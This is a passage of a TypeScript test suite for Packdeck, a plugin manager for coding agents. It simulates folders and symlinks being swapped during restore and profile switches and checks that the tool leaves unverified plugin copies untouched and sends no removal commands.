  assert.ok(lines.some((line) => line.includes("pd-work") && line.includes("its staging folder was seen at one look and found missing at another") && line.includes("its staging folder was left as it is")), text);
  assert.ok(!lines.some((line) => line.includes("pd-work") && line.includes("disappeared")), text);
});

// A plain folder put in the staging folder's place after it was made is neither written into nor removed.
test("restore leaves a plain folder that replaced its staging folder alone", (t) => {
  const { homes, engine, notes } = withRunner(t, () => {});
  const part = notes();
  engine.allowPart(part.id, part.hash);
  const staging = path.join(homes.packdeck, "generated", "marketplace", "plugins", "pd-work.next");
  let swapped = false;
  const chmod = fs.chmodSync;
  t.mock.method(fs, "chmodSync", (file: fs.PathLike, ...rest: unknown[]) => {
    const answer = (chmod as (...args: unknown[]) => unknown)(file, ...rest);
    if (!swapped) {
      swapped = true;
      fs.renameSync(staging, `${staging}-moved`);
      fs.mkdirSync(staging);
      fs.writeFileSync(path.join(staging, "keep.txt"), "kept\n");
    }
    return answer;
  });
  const lines = engine.restore();
  assert.ok(swapped);
  assert.deepEqual(fs.readdirSync(staging), ["keep.txt"], "the replacement folder was not written into or removed");
  assert.ok(lines.some((line) => line.includes("pd-work (its staging folder was replaced while it was written; its staging folder was left as it is)") &&line.includes("did not rewrite them")), lines.join(String.fromCharCode(10)));
});

// Source: the choice that Restore leaves a folder alone unless it can verify it is the one it made. The staging folder is
// deleted and another made at its name at once, which a volume such as Linux ext4 gives the deleted folder's number.
test("restore leaves a folder made at the staging name just after its staging folder was deleted", (t) => {
  const { homes, engine, notes } = withRunner(t, () => {});
  const part = notes();
  engine.allowPart(part.id, part.hash);
  const staging = path.join(homes.packdeck, "generated", "marketplace", "plugins", "pd-work.next");
  let swapped = false;
  const chmod = fs.chmodSync;
  t.mock.method(fs, "chmodSync", (file: fs.PathLike, ...rest: unknown[]) => {
    const answer = (chmod as (...args: unknown[]) => unknown)(file, ...rest);
    if (!swapped) {
      swapped = true;
      fs.rmSync(staging, { recursive: true, force: true });
      fs.mkdirSync(staging);
      fs.writeFileSync(path.join(staging, "keep.txt"), "kept\n");
    }
    return answer;
  });
  const lines = engine.restore();
  assert.ok(swapped);
  assert.deepEqual(listing(staging), ["keep.txt"], "the folder made in its place was not written into or removed");
  assert.ok(lines.some((line) => line.includes("pd-work (its staging folder was replaced while it was written; its staging folder was left as it is)")), lines.join(String.fromCharCode(10)));
});

// Source: the choice that Restore leaves a folder alone unless it can verify it is the one it moved or made. Here the
// folder is deleted and another made at its name just before Packdeck opens it to hold it, so the folder opened is not the
// one its last look saw, though a volume such as Linux ext4 can give it the same number.
// empty leaves the folder made empty, as a folder just made is.
function swapBeforeHold(t: test.TestContext, target: string, empty = false) {
  let swapped = false;
  const open = fs.openSync;
  t.mock.method(fs, "openSync", (file: fs.PathLike, flags: unknown, ...rest: unknown[]) => {
    const reads = typeof flags === "number" && (flags & (fs.constants.O_WRONLY | fs.constants.O_RDWR | fs.constants.O_CREAT)) === 0;
    if (!swapped && reads && path.resolve(String(file)) === target) {
      swapped = true;
      fs.rmSync(target, { recursive: true, force: true });
      fs.mkdirSync(target);
      if (!empty) fs.writeFileSync(path.join(target, "keep.txt"), "not Packdeck's");
    }
    return (open as (...args: unknown[]) => number)(file, flags, ...rest);
  });
  return () => swapped;
}

test("restore leaves a folder made at the plugin's name just before it is held to be moved aside", (t) => {
  const { homes, engine, notes } = withRunner(t, () => {});
  const part = notes();
  engine.allowPart(part.id, part.hash);
  const plugin = path.join(homes.packdeck, "generated", "marketplace", "plugins", "pd-work");
  const swapped = swapBeforeHold(t, plugin);
  const lines = engine.restore();
  assert.ok(swapped());
  assert.deepEqual(listing(plugin), ["keep.txt"], "the folder made at the plugin's name was not moved aside or removed");
  assert.equal(fs.existsSync(`${plugin}.previous`), false, "nothing was moved aside");
  assert.ok(lines.some((line) => line.includes("pd-work") && line.includes("held by something this write cannot confirm as that plugin")), lines.join(String.fromCharCode(10)));
});

test("restore leaves a folder made at the staging name just before it is held", (t) => {
  const { homes, engine, notes } = withRunner(t, () => {});
  const part = notes();
  engine.allowPart(part.id, part.hash);
  const plugin = path.join(homes.packdeck, "generated", "marketplace", "plugins", "pd-work");
  const swapped = swapBeforeHold(t, `${plugin}.next`);
  const lines = engine.restore();
  assert.ok(swapped());
  assert.deepEqual(listing(`${plugin}.next`), ["keep.txt"], "the folder made at the staging name was not written into or removed");
  assert.ok(fs.existsSync(path.join(plugin, "codex-mcp.json")), "the published plugin was left as it was");
  assert.ok(lines.some((line) => line.includes("pd-work") && line.includes("could not be confirmed")), lines.join(String.fromCharCode(10)));
});

// Source: the choice that Restore leaves a folder alone unless it can verify it. An empty folder made at the staging name
// just before it is held passes the emptiness check, so only the hold can refuse it, and it does so before the folder is
// listed or anything is written into it.
test("restore refuses an empty folder made at the staging name just before it is held, before listing it", (t) => {
  const { homes, engine, notes } = withRunner(t, () => {});
  const part = notes();
  engine.allowPart(part.id, part.hash);
  const plugin = path.join(homes.packdeck, "generated", "marketplace", "plugins", "pd-work");
  const staging = `${plugin}.next`;
  const swapped = swapBeforeHold(t, staging, true);
  let listed = 0;
  const opendir = fs.opendirSync;
  t.mock.method(fs, "opendirSync", (file: fs.PathLike, ...rest: unknown[]) => {
    if (swapped() && path.resolve(String(file)) === staging) listed += 1;
    return (opendir as (...args: unknown[]) => fs.Dir)(file, ...rest);
  });
  const lines = engine.restore();
  assert.ok(swapped());
  assert.equal(listed, 0, "the folder made at the staging name was not listed");
  assert.deepEqual(listing(staging), [], "nothing was written into the folder made at the staging name");
  assert.ok(fs.existsSync(path.join(plugin, "codex-mcp.json")), "the published plugin was left as it was");
  assert.ok(lines.some((line) => line.includes("pd-work") && line.includes("could not be confirmed")), lines.join(String.fromCharCode(10)));
});

// Source: the choice that Restore moves or removes a plugin folder only once it can verify it. A plugin folder holding a
// file Packdeck did not write there does not match Packdeck's record of what it published, so it is left at its name
// whole and restore says it may still hold a tool server, without advice to remove it.
test("restore leaves a plugin that does not match Packdeck's record of what it published at its name", (t) => {
  const { homes, engine, notes } = withRunner(t, () => {});
  const part = notes();
  engine.allowPart(part.id, part.hash);
  const plugin = path.join(homes.packdeck, "generated", "marketplace", "plugins", "pd-work");
  fs.writeFileSync(path.join(plugin, "keep.txt"), "not Packdeck's");
  const before = (fs.readdirSync(plugin, { recursive: true }) as string[]).sort();
  const lines = engine.restore();
  assert.deepEqual((fs.readdirSync(plugin, { recursive: true }) as string[]).sort(), before, "the plugin folder was not moved aside or changed");
  assert.equal(fs.existsSync(`${plugin}.previous`), false, "nothing was moved aside");
  assert.ok(lines.some((line) => line.includes("pd-work") && line.includes("does not match Packdeck's record of the plugin it published there") && line.includes("may still hold hooks or tool servers")), lines.join(String.fromCharCode(10)));
  assert.ok(lines.some((line) => line.includes(path.join(plugin, "codex-mcp.json")) && line.includes("Packdeck left that generated plugin as it is")), lines.join(String.fromCharCode(10)));
  assert.ok(!lines.some((line) => line.includes(plugin) && /\bremove\b/.test(line)), lines.join(String.fromCharCode(10)));
});

// Source: the same choice. A plugin with no record of what Packdeck published there, such as one written before Packdeck
// kept that record, cannot be verified, so it is left at its name whole and named, with no advice to remove it.
test("restore leaves a plugin with no record of what Packdeck published there at its name", (t) => {
  const { homes, engine, notes } = withRunner(t, () => {});
  const part = notes();
  engine.allowPart(part.id, part.hash);
  const plugin = path.join(homes.packdeck, "generated", "marketplace", "plugins", "pd-work");
  fs.rmSync(path.join(homes.packdeck, "generated", "published", "pd-work.json"));
  const before = (fs.readdirSync(plugin, { recursive: true }) as string[]).sort();
  const lines = engine.restore();
  assert.deepEqual((fs.readdirSync(plugin, { recursive: true }) as string[]).sort(), before, "the plugin folder was not moved aside or changed");
  assert.ok(lines.some((line) => line.includes("pd-work") && line.includes("does not match Packdeck's record of the plugin it published there")), lines.join(String.fromCharCode(10)));
  assert.ok(lines.some((line) => line.includes(path.join(plugin, "codex-mcp.json")) && line.includes("Packdeck left that generated plugin as it is")), lines.join(String.fromCharCode(10)));
  assert.ok(!lines.some((line) => line.includes(plugin) && /\bremove\b/.test(line)), lines.join(String.fromCharCode(10)));
});

// Source: the same choice. Something put in the plugin moved aside after the move is not removed with it.
test("restore does not remove the plugin it moved aside once something else is put in it", (t) => {
  const run = backupRun(t, "published", ({ previous }) => {
    fs.writeFileSync(path.join(previous, "keep.txt"), "not Packdeck's");
  });
  assert.ok(fs.existsSync(path.join(run.previous, "keep.txt")), "the file put in the plugin moved aside is still there");
  assert.deepEqual(run.tree(run.previous).filter((entry) => !entry.startsWith("keep.txt")), run.tree(run.snapshot), "the plugin moved aside is otherwise whole");
  assert.ok(run.left.some((line) => line.includes("no longer holds exactly what Packdeck's record says it published, so it was not removed")), run.left.join(" | "));
});

// Source: the same choice. A file put in the staging folder at a name the writer writes later is neither written over nor
// removed: the write stops, the files the writer did write are removed, and the folder is left with that file in it.
test("restore neither writes over nor removes a file it did not write in its staging folder", (t) => {
  const { homes, engine, notes } = withRunner(t, () => {});
  const part = notes();
  engine.allowPart(part.id, part.hash);
  const plugin = path.join(homes.packdeck, "generated", "marketplace", "plugins", "pd-work");
  const staging = `${plugin}.next`;
  let placed = false;
  const chmod = fs.chmodSync;
  t.mock.method(fs, "chmodSync", (file: fs.PathLike, ...rest: unknown[]) => {
    const answer = (chmod as (...args: unknown[]) => unknown)(file, ...rest);
    if (!placed && path.resolve(String(file)).startsWith(staging + path.sep)) {
      placed = true;
      fs.mkdirSync(path.join(staging, ".claude-plugin"), { recursive: true });
      fs.writeFileSync(path.join(staging, ".claude-plugin", "plugin.json"), "not Packdeck's");
    }
    return answer;
  });
  const lines = engine.restore();
  assert.ok(placed);
  assert.equal(fs.readFileSync(path.join(staging, ".claude-plugin", "plugin.json"), "utf8"), "not Packdeck's", "the file was not written over");
  assert.deepEqual(fs.readdirSync(staging, { recursive: true }).map(String).sort(), [".claude-plugin", path.join(".claude-plugin", "plugin.json")], "only that file and its folder are left");
  assert.ok(fs.existsSync(path.join(plugin, "codex-mcp.json")), "the published plugin was left as it was");
  assert.ok(lines.some((line) => line.includes("pd-work (something this write did not write appeared in its staging folder; its staging folder was left as it is with what is in it")), lines.join(String.fromCharCode(10)));
});

// Source: review of restore's cleanup. What the cleanup removes is what this write created, never what it meant to write:
// a file put at a name the writer writes later is left even when it holds the very bytes the writer would have written.
test("restore leaves a file it did not create in its staging folder even when it holds what Packdeck would write there", (t) => {
  const { homes, engine, notes } = withRunner(t, () => {});
  const part = notes();
  engine.allowPart(part.id, part.hash);
  const plugin = path.join(homes.packdeck, "generated", "marketplace", "plugins", "pd-work");
  const staging = `${plugin}.next`;
  // The manifest restore writes names the same profile as the one published, so its bytes are the published one's.
  const manifest = fs.readFileSync(path.join(plugin, "plugin.json"));
  let placed = false;
  const chmod = fs.chmodSync;
  t.mock.method(fs, "chmodSync", (file: fs.PathLike, ...rest: unknown[]) => {
    const answer = (chmod as (...args: unknown[]) => unknown)(file, ...rest);
    if (!placed && path.resolve(String(file)).startsWith(staging + path.sep)) {
      placed = true;
      fs.writeFileSync(path.join(staging, "plugin.json"), manifest);
    }
    return answer;
  });
  const lines = engine.restore();
  assert.ok(placed);
  assert.deepEqual(fs.readdirSync(staging, { recursive: true }).map(String), ["plugin.json"], "only that file is left");
  assert.deepEqual(fs.readFileSync(path.join(staging, "plugin.json")), manifest);
  assert.ok(lines.some((line) => line.includes("pd-work (something this write did not write appeared in its staging folder; its staging folder was left as it is with what is in it")), lines.join(String.fromCharCode(10)));
});

// Source: review of restore's skill copies. A skill's text and its other files are only ever created in the staging folder,
// as every other file there is: one put at either name first is neither written over nor removed.
for (const file of ["SKILL.md", "checklist.md"]) {
  test(`restore neither writes over nor removes a skill's ${file} it did not write in its staging folder`, (t) => {
    const root = fs.mkdtempSync(path.join(os.tmpdir(), "packdeck-plugin-parts-"));
    t.after(() => fs.rmSync(root, { recursive: true, force: true }));
    const kit = path.join(root, "kit");
    fs.cpSync(toolkit, kit, { recursive: true });
    fs.writeFileSync(path.join(kit, "skills", "review-pr", "checklist.md"), "- tests pass\n");
    const homes = defaultHomes(root);
    const engine = openEngine({ home: homes.packdeck, homes, allowRoots: [root], registerWithCli: true, runner: { run: () => success } });
    const pack = engine.add(kit);
    engine.createProfile("Work");
    engine.addToProfile("Work", pack.id);
    engine.on("Work");
    const part = (engine.parts() as Part[]).find((item) => item.label === "tool server notes")! as Part & { id: string; hash: string };
    engine.allowPart(part.id, part.hash);
    const plugin = path.join(homes.packdeck, "generated", "marketplace", "plugins", "pd-work");
    const staging = `${plugin}.next`;
    let placed: string | null = null;
    const make = fs.mkdirSync;
    t.mock.method(fs, "mkdirSync", (folder: fs.PathLike, ...rest: unknown[]) => {
      const answer = (make as (...args: unknown[]) => unknown)(folder, ...rest);
      if (placed === null && path.dirname(path.resolve(String(folder))) === path.join(staging, "skills")) {
        placed = path.join(String(folder), file);
        fs.writeFileSync(placed, "not Packdeck's");
      }
      return answer;
    });
    const lines = engine.restore();
    assert.ok(placed);
    assert.equal(fs.readFileSync(placed, "utf8"), "not Packdeck's", "the file was not written over");
    const skill = path.basename(path.dirname(placed));
    assert.deepEqual(fs.readdirSync(staging, { recursive: true }).map((name) => String(name).split(path.sep).join("/")).sort(), ["skills", `skills/${skill}`, `skills/${skill}/${file}`], "only that file and its folders are left");
    assert.ok(fs.existsSync(path.join(plugin, "codex-mcp.json")), "the published plugin was left as it was");
    assert.ok(lines.some((line) => line.includes("pd-work (something this write did not write appeared in its staging folder; its staging folder was left as it is with what is in it")), lines.join(String.fromCharCode(10)));
  });
}

// A missing leaf below a link is not a plugin that was never written: restore names it as not rewritten.
test("restore names a generated plugin whose folder above is a link instead of calling its missing leaf absent", (t) => {
  const { homes, engine } = withRunner(t, () => {});
  const plugins = path.join(homes.packdeck, "generated", "marketplace", "plugins");
  const elsewhere = path.join(path.dirname(homes.packdeck), "elsewhere-plugins");
  fs.renameSync(plugins, elsewhere);
  fs.mkdirSync(path.join(elsewhere, "pd-work"), { recursive: true });
  fs.symlinkSync(elsewhere, plugins, "junction");
  fs.rmSync(path.join(elsewhere, "pd-work"), { recursive: true, force: true });
  const lines = engine.restore();
  assert.ok(lines.some((line) => line.includes("pd-work") && line.includes("did not rewrite them")), lines.join(String.fromCharCode(10)));
});

// A generated plugin path that is a dangling link is not a plugin that was never written: restore names it as not rewritten.
test("restore names a generated plugin whose path is a link to nothing instead of calling it absent", (t) => {
  const { homes, engine } = withRunner(t, () => {});
  const plugin = path.join(homes.packdeck, "generated", "marketplace", "plugins", "pd-work");
  fs.rmSync(plugin, { recursive: true, force: true });
  fs.symlinkSync(path.join(path.dirname(homes.packdeck), "nowhere"), plugin, "junction");
  const lines = engine.restore();
  assert.ok(lines.some((line) => line.includes("pd-work") && line.includes("did not rewrite them")), lines.join(String.fromCharCode(10)));
});

// The skip stays in what restore says when a later plugin's rewrite fails.
test("restore still names a skipped generated plugin when a later plugin's rewrite fails", (t) => {
  const { homes, engine, pack } = withRunner(t, () => {});
  engine.createProfile("Play");
  engine.addToProfile("Play", pack.id);
  engine.on("Play");
  const plugins = path.join(homes.packdeck, "generated", "marketplace", "plugins");
  const behind = path.join(path.dirname(homes.packdeck), "behind-staging");
  fs.mkdirSync(behind, { recursive: true });
  fs.symlinkSync(behind, path.join(plugins, "pd-work.next"), "junction");
  const rename = fs.renameSync;
  t.mock.method(fs, "renameSync", (from: fs.PathLike, to: fs.PathLike) => {
    if (String(from) === path.join(plugins, "pd-play.next")) throw new Error("disk full");
    return rename(from, to);
  });
  assert.throws(() => engine.restore(), (error: Error) => /pd-play was not written: disk full/.test(error.message) && /pd-work/.test(error.message) && /did not rewrite them/.test(error.message));
  assert.deepEqual(fs.readdirSync(behind), []);
});

// Codex's own install runs, as a real process, with CODEX_HOME set to the place Packdeck wrote Codex's settings, even
// when the Codex home's spelling leads elsewhere by the time the install starts.
test("codex plugin add runs in the Codex home whose settings were written, though the home's link moves after", (t) => {
  const root = fs.mkdtempSync(path.join(os.tmpdir(), "packdeck-plugin-parts-"));
  t.after(() => fs.rmSync(root, { recursive: true, force: true }));
  const homes = defaultHomes(root);
  const [first, second] = [path.join(root, "codex-first"), path.join(root, "codex-second")];
  for (const folder of [first, second]) fs.mkdirSync(folder);
  fs.mkdirSync(path.dirname(homes.codex), { recursive: true });
  fs.symlinkSync(first, homes.codex, "junction");
  // Stand-ins for the agents on a PATH of their own, so no installed agent or real agent home is used: codex writes
  // the CODEX_HOME it was started with; claude and agy do nothing.
  const tools = path.join(root, "tools");
  fs.mkdirSync(tools);
  const marker = path.join(root, "codex-home.txt");
  if (process.platform === "win32") {
    fs.writeFileSync(path.join(tools, "codex.cmd"), `@echo %CODEX_HOME%>"${marker}"\r\n`);
    for (const agent of ["claude", "agy"]) fs.writeFileSync(path.join(tools, `${agent}.cmd`), "@exit /b 0\r\n");
  } else {
    fs.writeFileSync(path.join(tools, "codex"), `#!/bin/sh\nprintf %s "$CODEX_HOME" > '${marker}'\n`, { mode: 0o755 });
    for (const agent of ["claude", "agy"]) fs.writeFileSync(path.join(tools, agent), "#!/bin/sh\nexit 0\n", { mode: 0o755 });
  }
  const system = process.platform === "win32" ? [path.join(process.env.SystemRoot ?? "C:\\Windows", "System32")] : ["/usr/bin", "/bin"];
  const env: NodeJS.ProcessEnv = Object.fromEntries(Object.entries(process.env).filter(([key]) => key.toUpperCase() !== "PATH" && !key.toUpperCase().startsWith("PACKDECK_")));
  Object.assign(env, { PATH: [tools, ...system].join(path.delimiter), CODEX_HOME: homes.codex });
  let moved = false;
  const engine = openEngine({
    home: homes.packdeck,
    homes,
    allowRoots: [root],
    registerWithCli: true,
    runner: commandRunner(env, homes),
    beforeWrite: (file) => {
      // Codex's settings are written by now; its home's link is pointed at another folder before codex runs.
      if (moved || path.basename(file) !== "config.json") return;
      moved = true;
      fs.unlinkSync(homes.codex);
      fs.symlinkSync(second, homes.codex, "junction");
    },
  });
  const pack = engine.add(toolkit);
  engine.createProfile("Work");
  engine.addToProfile("Work", pack.id);
  const { effects } = engine.on("Work");
  assert.ok(moved);
  assert.ok(fs.existsSync(path.join(first, "config.toml")));
  assert.equal(fs.readFileSync(marker, "utf8").trim(), fs.realpathSync.native(first));
  assert.ok(effects.includes(`Codex: reported installing pd-work@packdeck, but Packdeck found no copy of it in the Codex home ${fs.realpathSync.native(first)}, so Packdeck does not manage it and packdeck restore will not uninstall it`), effects.join("\n"));
});

// Antigravity's copy is recorded as Packdeck's only at the place the switch checked: an Antigravity home pointed at
// another folder during the install leaves the copy found there unclaimed, with a notice.
test("an Antigravity install is not recorded for a home that leads elsewhere by the time it finishes", (t) => {
  const root = fs.mkdtempSync(path.join(os.tmpdir(), "packdeck-plugin-parts-"));
  t.after(() => fs.rmSync(root, { recursive: true, force: true }));
  const homes = defaultHomes(root);
  const [first, second] = [path.join(root, "gemini-first"), path.join(root, "gemini-second")];
  for (const folder of [first, second]) fs.mkdirSync(folder);
  fs.mkdirSync(path.dirname(homes.gemini), { recursive: true });
  fs.symlinkSync(first, homes.gemini, "junction");
  const other = path.join(second, "plugins", "pd-work");
  fs.mkdirSync(other, { recursive: true });
  fs.writeFileSync(path.join(other, "mine.txt"), "put here by hand");
  const runner: CommandRunner = {
    run: (agent, args) => {
      agyInstall(homes, agent, args);
      if (agent === "agy" && args[1] === "install") {
        fs.unlinkSync(homes.gemini);
        fs.symlinkSync(second, homes.gemini, "junction");
      }
      return success;
    },
  };
  const engine = openEngine({ home: homes.packdeck, homes, allowRoots: [root], registerWithCli: true, runner });
  const pack = engine.add(toolkit);
  engine.createProfile("Work");
  engine.addToProfile("Work", pack.id);
  const { effects } = engine.on("Work");
  const recorded = Object.keys(JSON.parse(fs.readFileSync(path.join(homes.packdeck, "state.json"), "utf8")).antigravityCopies ?? {});
  assert.deepEqual(recorded.filter((key) => key.startsWith(fs.realpathSync.native(second))), []);
  assert.ok(effects.includes(`Antigravity's copy at ${path.join(fs.realpathSync.native(first), "plugins", "pd-work")} could not be checked after its install, since the Antigravity home now leads elsewhere, so Packdeck does not count it as its own; it may still run hooks or tool servers`), effects.join("\n"));
});

// agy opens the Antigravity home by its usual route, so once that route leads to another folder than the one whose
// copies the switch checked, agy is sent nothing for a profile's plugin: the copy it would change was never checked.
test("agy is sent nothing once the Antigravity home leads to another folder than the one checked", (t) => {
  const root = fs.mkdtempSync(path.join(os.tmpdir(), "packdeck-plugin-parts-"));
  t.after(() => fs.rmSync(root, { recursive: true, force: true }));
  const homes = defaultHomes(root);
  const [first, second] = [path.join(root, "gemini-first"), path.join(root, "gemini-second")];
  for (const folder of [first, second]) fs.mkdirSync(folder);
  fs.mkdirSync(path.dirname(homes.gemini), { recursive: true });
  fs.symlinkSync(first, homes.gemini, "junction");
  const sent: string[][] = [];
  const runner: CommandRunner = {
    run: (agent, args) => {
      if (agent === "agy") sent.push(args);
      agyInstall(homes, agent, args);
      // Claude's install runs just before agy's; the Antigravity home is pointed at another folder then.
      if (agent === "claude" && args[1] === "install") {
        fs.unlinkSync(homes.gemini);
        fs.symlinkSync(second, homes.gemini, "junction");
      }
      return success;
    },
  };
  const engine = openEngine({ home: homes.packdeck, homes, allowRoots: [root], registerWithCli: true, runner });
  const pack = engine.add(toolkit);
  engine.createProfile("Work");
  engine.addToProfile("Work", pack.id);
  const { effects } = engine.on("Work");
  assert.deepEqual(sent.filter((args) => args.includes("pd-work") || args.some((arg) => arg.endsWith("pd-work"))), []);
  assert.ok(!fs.existsSync(path.join(second, "plugins", "pd-work")));
  const copy = path.join(fs.realpathSync.native(first), "plugins", "pd-work");
  assert.ok(effects.includes(`Antigravity's copy at ${copy} could not be checked, since the Antigravity home now leads elsewhere, so Packdeck left it as it is; it may still run hooks or tool servers`), effects.join("\n"));
});

// Codex's settings are written only where no copy of a profile's plugin is one this library cannot verify it
// installed, checked at the very place they are about to be written, though the Codex home led elsewhere as the switch began.
test("codex settings are not written beside a copy Packdeck did not install, though the home moved there during the switch", (t) => {
  const root = fs.mkdtempSync(path.join(os.tmpdir(), "packdeck-plugin-parts-"));
  t.after(() => fs.rmSync(root, { recursive: true, force: true }));
  const homes = defaultHomes(root);
  const [first, second] = [path.join(root, "codex-first"), path.join(root, "codex-second")];
  for (const folder of [first, second]) fs.mkdirSync(folder);
  // A copy installed by hand in the second home, in the version folder Codex's cache uses.
  fs.mkdirSync(path.join(second, "plugins", "cache", "packdeck", "pd-work", "0.1.0"), { recursive: true });
  fs.mkdirSync(path.dirname(homes.codex), { recursive: true });
  fs.symlinkSync(first, homes.codex, "junction");
  const sent: string[][] = [];
  let moved = false;
  const engine = openEngine({
    home: homes.packdeck,
    homes,
    allowRoots: [root],
    registerWithCli: true,
    runner: { run: (agent, args) => (agent === "codex" && sent.push(args), success) },
    beforeWrite: (file) => {
      // Claude's settings are written before Codex's; the Codex home is pointed at the second folder then.
      if (moved || path.basename(file) !== "settings.json") return;
      moved = true;
      fs.unlinkSync(homes.codex);
      fs.symlinkSync(second, homes.codex, "junction");
    },
  });
  const pack = engine.add(toolkit);
  engine.createProfile("Work");
  engine.addToProfile("Work", pack.id);
  assert.throws(() => engine.on("Work"), /Codex plugin pd-work@packdeck is installed, but this Packdeck library cannot verify it installed that copy/);
  assert.ok(moved);
  assert.ok(!fs.existsSync(path.join(second, "config.toml")));
  assert.deepEqual(sent, []);
});

// Codex's cached copy counts as Packdeck's only on a route from the Codex home with no link: a cache folder moved and
// linked back holds the very folder Packdeck's install left, yet restore does not ask Codex to remove it.
test("restore does not remove a Codex copy whose cache folder is reached through a link", (t) => {
  const sent: string[][] = [];
  const { homes, engine } = withRunner(t, (homes, agent, args) => {
    if (agent === "codex") sent.push(args);
    if (agent === "codex" && args[1] === "add") codexAdd(homes, args[2]);
  });
  const cache = path.join(homes.codex, "plugins", "cache", "packdeck");
  assert.ok(fs.readdirSync(path.join(cache, "pd-work")).length > 0);
  const moved = path.join(homes.codex, "plugins", "cache-moved");
  fs.renameSync(cache, moved);
  fs.symlinkSync(moved, cache, "junction");
  sent.length = 0;
  engine.restore();
  assert.deepEqual(sent.filter((args) => args[1] === "remove"), []);
  assert.match(fs.readFileSync(path.join(homes.codex, "config.toml"), "utf8"), /\[plugins\."pd-work@packdeck"\]/);
});

// A native Antigravity plugin a profile takes over is switched only in the Antigravity home the switch checked: once
// that home leads to another folder, agy is sent nothing for it either.
test("agy does not switch a taken-over native plugin once the Antigravity home leads elsewhere", (t) => {
  const root = fs.mkdtempSync(path.join(os.tmpdir(), "packdeck-plugin-parts-"));
  t.after(() => fs.rmSync(root, { recursive: true, force: true }));
  const homes = defaultHomes(root);
  const source = path.join(root, "source", "toolkit");
  fs.cpSync(toolkit, source, { recursive: true });
  const manifest = path.join(source, ".claude-plugin", "plugin.json");
  fs.writeFileSync(manifest, JSON.stringify({ ...JSON.parse(fs.readFileSync(manifest, "utf8")), name: "toolbelt" }));
  const [first, second] = [path.join(root, "gemini-first"), path.join(root, "gemini-second")];
  for (const folder of [first, second]) {
    fs.mkdirSync(path.join(folder, "plugins", "toolbelt"), { recursive: true });
    fs.writeFileSync(path.join(folder, "config.json"), JSON.stringify({ plugins: { toolbelt: { enabled: false } } }));
  }
  fs.mkdirSync(path.dirname(homes.gemini), { recursive: true });
  fs.symlinkSync(first, homes.gemini, "junction");
  const sent: string[][] = [];
  const runner: CommandRunner = {
    run: (agent, args) => {
      if (agent === "agy") sent.push(args);
      // Claude's install runs before agy's commands; the Antigravity home is pointed at another folder then.
      if (agent === "claude" && args[1] === "install") {
        fs.unlinkSync(homes.gemini);
        fs.symlinkSync(second, homes.gemini, "junction");
      }
      return success;
    },
  };
  const engine = openEngine({ home: homes.packdeck, homes, allowRoots: [root], registerWithCli: true, runner });
  const pack = engine.add(source);
  engine.createProfile("Work");
  engine.addToProfile("Work", pack.id);
  const { effects } = engine.on("Work");
  assert.deepEqual(JSON.parse(fs.readFileSync(path.join(first, "config.json"), "utf8")).plugins.toolbelt, { enabled: true });
  assert.deepEqual(sent.filter((args) => args.includes("toolbelt")), []);
  assert.deepEqual(JSON.parse(fs.readFileSync(path.join(second, "config.json"), "utf8")).plugins.toolbelt, { enabled: false });
  const copy = path.join(fs.realpathSync.native(first), "plugins", "toolbelt");
  assert.ok(effects.includes(`Antigravity's copy at ${copy} could not be checked, since the Antigravity home now leads elsewhere, so Packdeck left it as it is; it may still run hooks or tool servers`), effects.join("\n"));
});

// A version folder of Codex's cache that is a link is a copy Packdeck cannot check: never absent, so a switch with
// agent commands on changes nothing while it stays, as for any copy Packdeck cannot verify it installed.
test("a linked version folder in Codex's cache counts as a copy Packdeck cannot verify", (t) => {
  const sent: string[][] = [];
  const { homes, engine } = withRunner(t, (homes, agent, args) => {
    if (agent === "codex") sent.push(args);
    if (agent === "codex" && args[1] === "add") codexAdd(homes, args[2]);
  });
  const cache = path.join(homes.codex, "plugins", "cache", "packdeck", "pd-work");
  const [version] = fs.readdirSync(cache);
  const moved = path.join(homes.codex, "version-moved");
  fs.renameSync(path.join(cache, version), moved);
  fs.symlinkSync(moved, path.join(cache, version), "junction");
  sent.length = 0;
  assert.throws(() => engine.off("Work"), /Codex plugin pd-work@packdeck is installed, but this Packdeck library cannot verify it installed that copy/);
  assert.deepEqual(sent, []);
});

// Restore leaves a Codex copy it cannot check, with its install on record and the settings kept for it, and a later
// restore removes it once the cache is reached plainly again.
test("a restore that left a Codex copy it could not check removes it once the cache is plain again", (t) => {
  const sent: string[][] = [];
  const { homes, engine } = withRunner(t, (homes, agent, args) => {
    if (agent === "codex") sent.push(args);
    if (agent === "codex" && args[1] === "add") codexAdd(homes, args[2]);
    if (agent === "codex" && args[1] === "remove") fs.rmSync(path.join(homes.codex, "plugins", "cache", "packdeck", "pd-work"), { recursive: true, force: true });
  });
  const config = path.join(homes.codex, "config.toml");
  const cache = path.join(homes.codex, "plugins", "cache", "packdeck");
  const moved = path.join(homes.codex, "plugins", "cache-moved");
  fs.renameSync(cache, moved);
  fs.symlinkSync(moved, cache, "junction");
  sent.length = 0;
  const notices = engine.restore();
  assert.deepEqual(sent, []);
  assert.ok(notices.some((line) => line.startsWith("Codex's copy of pd-work@packdeck could not be checked")), notices.join("\n"));
  assert.match(fs.readFileSync(config, "utf8"), /\[plugins\."pd-work@packdeck"\]/);
  fs.unlinkSync(cache);
  fs.renameSync(moved, cache);
  engine.restore();
  assert.deepEqual(sent, [["plugin", "remove", "pd-work@packdeck"]]);
  assert.doesNotMatch(fs.existsSync(config) ? fs.readFileSync(config, "utf8") : "", /pd-work@packdeck|marketplaces\.packdeck/);
});

// Codex's profile folder in its cache being something Packdeck cannot list, such as a file in its place, is not an
// absent copy: a switch with agent commands on changes nothing while it stays, as for any copy it cannot verify.
test("a file in place of Codex's profile cache folder counts as a copy Packdeck cannot verify", (t) => {
  const sent: string[][] = [];
  const { homes, engine } = withRunner(t, (homes, agent, args) => {
    if (agent === "codex") sent.push(args);
    if (agent === "codex" && args[1] === "add") codexAdd(homes, args[2]);
  });
  const cache = path.join(homes.codex, "plugins", "cache", "packdeck", "pd-work");
  fs.rmSync(cache, { recursive: true });
  fs.writeFileSync(cache, "not a folder");
  sent.length = 0;
  assert.throws(() => engine.off("Work"), /Codex plugin pd-work@packdeck is installed, but this Packdeck library cannot verify it installed that copy/);
  assert.deepEqual(sent, []);
});

// Restore gives up a Codex install on record before sending its removal, then checks the settings once more: an edit
// made meanwhile sends nothing, keeps the edit and keeps the install, so a later restore removes it.
test("restore sends no Codex removal when the settings change after the install is given up, and finishes later", (t) => {
  const sent: string[][] = [];
  const { homes, engine } = withRunner(t, (homes, agent, args) => {
    if (agent === "codex") sent.push(args);
    if (agent === "codex" && args[1] === "add") codexAdd(homes, args[2]);
